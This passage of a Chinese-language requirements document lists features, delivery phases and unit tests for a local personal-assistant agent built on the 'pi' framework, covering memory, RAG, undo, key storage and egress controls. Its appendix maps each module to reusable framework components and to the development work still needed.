| `PA-RUN-06` | 语义动作配额（`ActionBudget`）：订阅 `intent:sync:budget` 与无弹窗单向棘轮（含 `limit: 0` 禁令）、`scope: 'run'` 沿追问链继承、工具级计次、两级快筛语义裁判（复用 `ollama-client.ts`）、并发 `inFlight` 硬拦截、按 `event.isError` 成功计次、裁判失败分流（fail-closed）、手动禁令跨分支保留、自适应 TUI 状态栏与 `/budget` | 二期 | §2.3 | 棘轮/追问继承/快筛/并发穿透/fail-closed/分支与手动禁令/UI 切换单测 |
| `PA-RUN-07` | 前置意图识别中枢（`intent-router`）：单次本地 `qwen3-4b` 推理（复用 1A `ollama-client.ts`）、`pi.events` 同步屏障（1200ms/1500ms、无黏性状态、收窄 `fast_path` 仅审模板/Skill 参数）、异步 `memory_write` 旁路（逻辑 `OR` 合并 `untrustedExternalInput`、按 `entry_id` 防复扫）、原文本长粘贴截断、客户端 $\le 1,750$ 预算、降级告警、`/intent` 与 Bad Case 采集 | 1B | §1.5 / §2.3 | 解耦/防注入/召回率（$\ge 90\%$）与误伤率（$\le 5\%$）/延迟降级单测 |
| `PA-CTX-04` | 解耦式回退（方案 C+ 增强）：**1A** 落地 `state/backups/` 写前快照（$> 20\text{MB}$ 升层 3）+ 按文件单步倒序 `/undo-edit`（排除 `knowledge/`、分离 `undo`/`redo` 槽防乒乓）+ 持久化 `FileStateTracker` 漂移感知与 `FILE_STALE_READ` 拦截；**1B** 补仿 Claude Code 的当前分支历史轮次列表 | 1A / 1B | §2.1 | 按文件单步回退/分离 redo/新建撤销/大文件升层 3/哈希冲突/分支与重启漂移拦截单测 |
| `PA-CTX-05` | 回答引用锚点（统一路径别名/归一化标题/页码及 `#p12-14` 范围/M2 卡片/URL）基于分支 `SourceIndex` 的确定性后置校验（忽略代码块示例；后置警告仅 TUI+Trace/审计，不改写持久化助手消息） | 1A | §3.3 | 伪造引用拦截、路径别名、跨页范围、标题归一化、分支隔离与防误报单测 |
| `PA-CTX-06` | `noContextFiles: true` 接管项目级 `AGENTS.md` 并直查 `ProjectTrustStore.get(cwd) === true`（仅限已信任 `cwd`/仓库根，目录信任单真相源）、三方 Skill 同名优先级（已信任项目 > `knowledge/skills/` > 内置）、`activeSkills[]` 分支持久化与 `/skills`、自定义提示词命令（`knowledge/prompts/`）与受控用户钩子（1C，`hook_script_hashes`） | 1A / 1C | §2.2 / §3.1 | 信任门控、冲突仲裁、前缀稳定与钩子权限边界单测 |
| `PA-MEM-04` | `/setup` 分级可跳过初始化（含 `git.exe`/Git Bash/局部身份/`.gitignore`、Ollama 双模型驻留与 `python3+pymupdf` 引导、无 Docker 宿主联网告知）、指定目录首次断点续建索引（含 `_index.md`）与 `/doctor` 一键体检（含 Node/Git Bash/`python3+pymupdf`/Ollama 双模型/磁盘/`state.sqlite` 损坏重建/静态前缀明细） | 1A | §3.5 | 中断续建、损坏库重建、`/doctor` 体检单测 + 真实笔记导入实测 |
| `PA-MEM-05` | 扫描件/混合 PDF 缺失页云端 OCR（$> 10$ 页成本闸门 + `evidence/parsed_cache/` 持久缓存）与 `evidence/raw_docs/` 下 docx/pptx/html/epub/图片笔记解析入库 | 1B | §3.3 | 各格式解析、缓存命中与成本闸门单测 |
| `PA-MEM-06` | 核心用户画像全链路：无状态抽取过滤（1A 分批 + 1B 单轮按 `entry_id` 去重 + `/fork`/`/clone` 继承水位线）、防投毒硬闸门（单轮 `hasExternalSource` 与逻辑 `OR` `untrustedExternalInput`）、显隐式三重切分、候选池 Top-10 粗筛与确定性晋升（含 `CLOSURE_EVENT` 联动）、有状态合并（乐观并发、`user_manual`/`locked` 保护、`suppressed.yaml` ULID `id` 防复生、`/memory undo` 单条 `mutation_id` 一致性校验）、`profile_revoke` 同步撤回、TTL/LRU 治理、快照注入（`mtime` 快检与 YAML 损坏降级）与离线评测（二期含兜底桶聚类建议槽位） | 1A（1B 接路由，1C 评测，二期聚类） | §2.1 / §3.2 / §7.2 / §11.1 | 抽取/切分/去重/晋升/合并/`undo`/`profile_revoke`/损坏降级单测 + 画像评测集（Precision $\ge 92\%$、误写 $\le 3\%$） |
| `PA-MEM-07` | M2 情景记忆演化与调度：Memory TOC 静态注入与裁剪（项目池 5 席、`project_key = null` 规则）、`memory_search`/`memory_get` 两阶段拉取与语义底线/理论上限 RRF 归一化/离线 FTS5 降级、确定性物化 Reducer（`UPDATE` 清空、`SUPERSEDE` 原子、`DELETE` 根 ID、文件序重放）、按分支与 `/fork`/`/clone` 水位线边界蒸馏（12K 分片）、`distill_jobs` 幂等队列/429 独立退避与死信隔离、`active_sessions` 租约表、后台 `bge-m3` 4–8 条/批微批接入 4 级调度器让路 | 1A | §1.5 / §2.1 / §3.1–§3.2 | TOC 裁剪/降级/原文下钻/Reducer/`/fork` 隔离/12K 分片/租约/死信队列与让路单测 |
| `PA-SEC-06` | 宿主侧外联出口管控：污染标记（含读超长粘贴落盘件）、出站参数检查、域名策略、只读抓取 | 1B | §4.4 | 注入外传场景拦截单测 |
| `PA-SEC-07` | 云端外发通道透明告知（`/setup` 与 `/doctor` 列出启用状态与数据流向）与 1B 云端 OCR 页数成本闸门 | 1A / 1B | §3.3–§3.5 | 状态透明展示与 OCR 闸门单测 |
| `PA-SEC-08` | API Key 经 DPAPI（`-NoProfile -NonInteractive`、UTF-8/Base64 单次批量解密、`proper-lockfile`+`mtime` 刷新）加密存储、配置明文检测、Hot-Reload 生效、完整 provider 环境变量黑名单子进程剥离 | 1A | §3.4 | 明文配置拒绝、批量加解密/并发刷新与环境变量剥离单测 + 本机实测 |
| `PA-SEC-09` | 宿主机白名单工具与 Git Bash 高危命令策略（含无 Docker 场景 B 宿主受控降级及联网风险告知） | 一期 | §3.5 / §4.5 | 宿主命令路由与拦截单测 |
| `PA-EVAL-02` | 日/月长期预算（含前台与后台成本，触顶暂停新后台云端任务）与 `/cost` 汇总 | 1C | §1.4 / §7.3 | 跨会话累计与触顶拒绝/暂停单测 |
| `PA-NFR-02` | 多实例工作区写锁（`state/writer.lock`、只读入队、1A 被动接管 / 1C 自动接管）、`session_shutdown` 按 `reason` 分流释锁与 `state.sqlite` WAL/`active_sessions` 并发保护 | 1A / 1C | §3.1–§3.2 / §11.1 | 并发写入、只读拦截、租约与锁接管单测 |
| `PA-NFR-03` | 数据 `schema_version`、`/migrate` 与 `index_meta` 嵌入模型版本失效重建 | 1C（1A 预留字段） | §3.1 / §11.1 | 迁移与版本不一致重建单测 |
| `PA-MA-01` | 星型只读子 Agent、HTML 跨模态 Reviewer、子 Agent 冲突升级（`ORC-007`）与 Curator 修剪 | 二期 | §9.3 / §10 | 二期并发、冲突升级与预算隔离测试 |

---

## 附录：`pi` 底座复用与一期二次开发切入点

| 需求模块 | `pi` 现有能力（可直接复用） | 一期二次开发重点 |
|---|---|---|
| 核心循环、状态机与模型协议 | `packages/agent`、`packages/ai`、`ModelRegistry`、`/thinking`、`/model`、`RetrySettings`、`AuthStorageBackend`、`ModelRuntimeAuthOverrides`、`withFileMutationQueue` + `proper-lockfile` | 双目录模型（Deny-list 优先、统一 Windows 路径规范化与 `project_key = null`）与平铺会话重定向；封装 `TaskRun` 状态机（审批暂停计时、`parentRunId` 继承 `taskId`、`verify_cmd` 同步与回归）、1A 单次预算护栏与 `runId`/`jobId`；1A 公共 `src/runtime/ollama-client.ts`、`OLLAMA_MAX_LOADED_MODELS >= 2`、4 级调度器、`session_shutdown` 按 `reason` 分流与前后台 429 独立退避；Windows DPAPI（`-NoProfile -NonInteractive`+`proper-lockfile`）适配 `AuthStorageBackend`；跨进程文件锁薄包装 `proper-lockfile`；空闲看门狗、重复指纹与主模型故障暂停报错 |
| System Prompt 与 Skills | `packages/coding-agent/src/core/system-prompt.ts`、`resource-loader.ts`（`noContextFiles`/`agentsFilesOverride`）、`skills.ts`、`ProjectTrustStore`、`/trust`、`/skill:<name>` | `customPrompt` 替换 `pi` 默认 `preamble` 并剔除默认 `docs`，组装个人助理静态前缀骨架（6,000 Tokens 软预算）+ 注入 `<user_profile>` + 事实/推断/假设区分纪律；接管 `AGENTS.md` 加载并直查 `ProjectTrustStore.get(cwd) === true`（仅限已信任 `cwd`/仓库根）；新增笔记整理与数据处理首批 Skills；实现三方 Skill/命令同名仲裁、`activeSkills[]` 分支持久化与 `/skills` 管理；基于 `ProjectTrustStore` 叠加 1C `hook_script_hashes` 变更复核 |
| 状态栏、会话管理与 TUI | `packages/coding-agent` TUI 渲染框架、`ReadonlyFooterDataProvider`、`pi.events`（`EventBus`）、`input`/`before_agent_start`/`context`/`tool_result` 钩子、`ctx.ui.setStatus`/`setWidget`/`notify`、`pi.appendEntry()`、`session_tree`、`/session` `/name` `/export` `/import` `/tree` `/fork` `/clone` `/resume`、`SessionSelectorComponent`、`streamingBehavior: "steer" \| "followUp"` | `input` 统一搬运图片与 TUI 剪贴板临时图路径 + 展开前长粘贴判定；`before_agent_start` 冻结 `display: false` `<agent_status>`（$\le 500$ Tokens 含 P3→P1 裁剪，复用 `ReadonlyFooterDataProvider` Git 分支）+ `context` 折叠保角色交替与缓存 + `tool_result` 纯文本图片守卫；专用 `todo` 工具与实时 TODO 面板；1B 新增 `intent-router`（`pi.events` 同步屏障 1200ms/1500ms + 客户端 $\le 1,750$ 预算 + 仅审模板/Skill 参数 + `/intent`；`ActionBudget` 与 `/budget` 留二期）；保留原生 `/resume` 作全库选择器并补充 `/sessions`（按 `project_key` 搜索/逻辑归档/禁删活跃会话的级联安全删除）；基于 `steer`/`followUp` 补充 `[未处理事件 i/N]` 编号与中断占位符标记 |
| 上下文压缩与保真 | `packages/coding-agent/src/core/compaction/compaction.ts`（`isSplitTurn`）、`turn_end` / `agent_before_settle` 同步边界钩子（`CompactionEntryDraft`）、`session_before_compact`、`truncateHead`/`truncateTail`/`formatSize` | 1A 保留原生 `usage`+overflow 自动 compaction 兜底，CJK 估算器服务静态/状态/切分预算；C1 仅豁免 `read` 其余工具全覆并复用 `truncateHead`/`truncateTail` 定向落盘至 `evidence/artifacts/`（防 `bash`/`grep` 套娃）；1B C2 经 `turn_end`/`agent_before_settle` 同步触发返回 `CompactionEntryDraft`（`maxSoftTokens = 60_000`），复用 `isSplitTurn` 两级切分，补无收益 < 15% 冷却防抖、外置状态/分支持久化 `/pin`/`SourceIndex` 校验全量与展示 $\le 800$ Tokens 分离、2 次熔断器与默认字面量/排除思考块的 `search_session_history` |
| 记忆与本地混合 RAG | `parseFrontmatter` / `stripFrontmatter`、`ctx.sessionManager.getBranch()` | 实现四区目录骨架（`evidence/raw_docs/`、`knowledge/.gitignore`、`state.sqlite` 含 `active_sessions`/`runtime_flags`）、M1 核心用户画像子系统（6 槽位 YAML 含 CJK `80/30 Tokens`、损坏降级与乐观并发 / `suppressed.yaml` ULID `id` / 冷归档 / 无状态 Extractor 含 `/fork`/`/clone` 水位线、单轮 `hasExternalSource` 与 `entry_id` 去重 / 候选池 Top-10 粗筛与 `CLOSURE_EVENT` 联动 / 有状态 Merger / `/memory undo` 单条 `mutation_id` / `profile_revoke` 同步撤回 / 快照缓存）、M2 情景记忆（Git 真相源 `events/YYYY-MM.jsonl` + `index/memory_index.sqlite` FTS5/向量、`state/state.sqlite` 队列与独立分支水位线、Memory TOC 项目池 5 席、`memory_search`/`memory_get` 与理论上限 RRF 归一化、`raw_pointers` 下钻、Reducer `UPDATE` 清空/`SUPERSEDE` 原子/`DELETE` 根 ID/文件序重放、12K 蒸馏分片与 4 级调度器让路）、`/memory` 控制命令（含 `runtime_flags` 持久 `/memory off`）、`notes/` 单轮新建 $\le 3$ 篇免审、`experience/` 全程强审与 `apply_note_changeset`（TOCTOU+失败回滚）Diff 审批、BOM/UTF-8/GB18030 解码、1A `python3+pymupdf` 含混合 PDF 结构感知切分、`_index.md` 标记区自动维护、写后单文件 FTS5 同步同事务清旧向量、SQLite FTS5 中文预分词去停用词 `OR`+`bm25()` + Ollama `bge-m3`（4–8 条/批）+ Rerank（Top-6 与 `source_doc` 席位限流）混合检索与知识库工具 |
| 工具治理、视觉、安全与沙箱 | `createBashToolDefinition(BashOperations)`、`createMcpExtension`、`createToolSearchExtension`、`exposure: "deferred"`、`setActiveTools()`（`toolsAdded`）、`Bm25Ranker`/`ToolRanker`、`copyToClipboard`、`detectSupportedImageMimeTypeFromFile`/`resizeImage`/`convertToPng`、`getShellConfig`、`generateDiffString`/`renderDiff` | 增补 `web_search` / `fetch_url` / `analyze_visual`（复用图片工具与媒体上限；`input` 搬运图片附件与剪贴板临时图 + `tool_result` 纯文本图片守卫）/ `profile_revoke` / `apply_note_changeset` / HITL（复用 Diff 预览 + 参数绑定审批与审计）/ `monitor_shell` 与跨进程检查点恢复；实现工具元数据/分层停用治理、副作用幂等保护、Deny-list 优先目录边界与外联出口边界、1A 写前快照（$> 20\text{MB}$ 升层 3）、写后自动校验、本地 Ollama Sidecar（`ollama-client.ts`、$\le 1,750$ 预算/3000ms/fail-closed）、`DockerBashOperations` 沙箱适配与无 Docker 场景 B 宿主降级（含联网告知）；基于 `createMcpExtension` + `createToolSearchExtension` 补极简能力目录、L2 `ToolRanker`（`bge-m3`+RRF）、`/mcp revoke` 审计与空搜熔断 |
| 自检、评估、留存与持续进化 | `packages/evals`（Docker 评估与报告骨架）、`SessionStats`、`cache-stats.ts`、`generateUnifiedPatch`/`renderDiff` | 扩展 RAG 召回率（含初始门槛）与核心画像离线评测流水线、端到端与轨迹前缀回归集、异源 LLM-as-a-Judge、本地 Trace 账本（复用 `SessionStats`/`cache-stats.ts` 口径，含前台 `runId`/后台 `jobId` 与留存清理）、离线 Mock 测试、`/feedback`、`/doctor` 体检（含配置损坏诊断放行、Git Bash、`python3+pymupdf`、双模型驻留与 `state.sqlite` 损坏重建）与 `/evolve` 离线提案工作流 |
| 通用能力补强 | print / JSON / RPC 运行模式、`AGENTS.md` 上下文文件与提示词模板（`resource-loader.ts`、`prompt-templates.ts`） | Headless 封装、解耦式回退（方案 C+：1A 写前快照 + 分离 `undo`/`redo` 的 `/undo-edit` + `FileStateTracker`；1B 历史轮次列表）、外联出口管控、云端通道透明告知、宿主机命令策略、`todo` 内置验收条件与 `verify_cmd` 安全边界、路径别名/跨页范围/仅 TUI+Trace 后置警告的引用锚点校验、schema 迁移与 `index_meta`、`/setup` 与 `/doctor`、多格式解析与长期预算 `/cost` |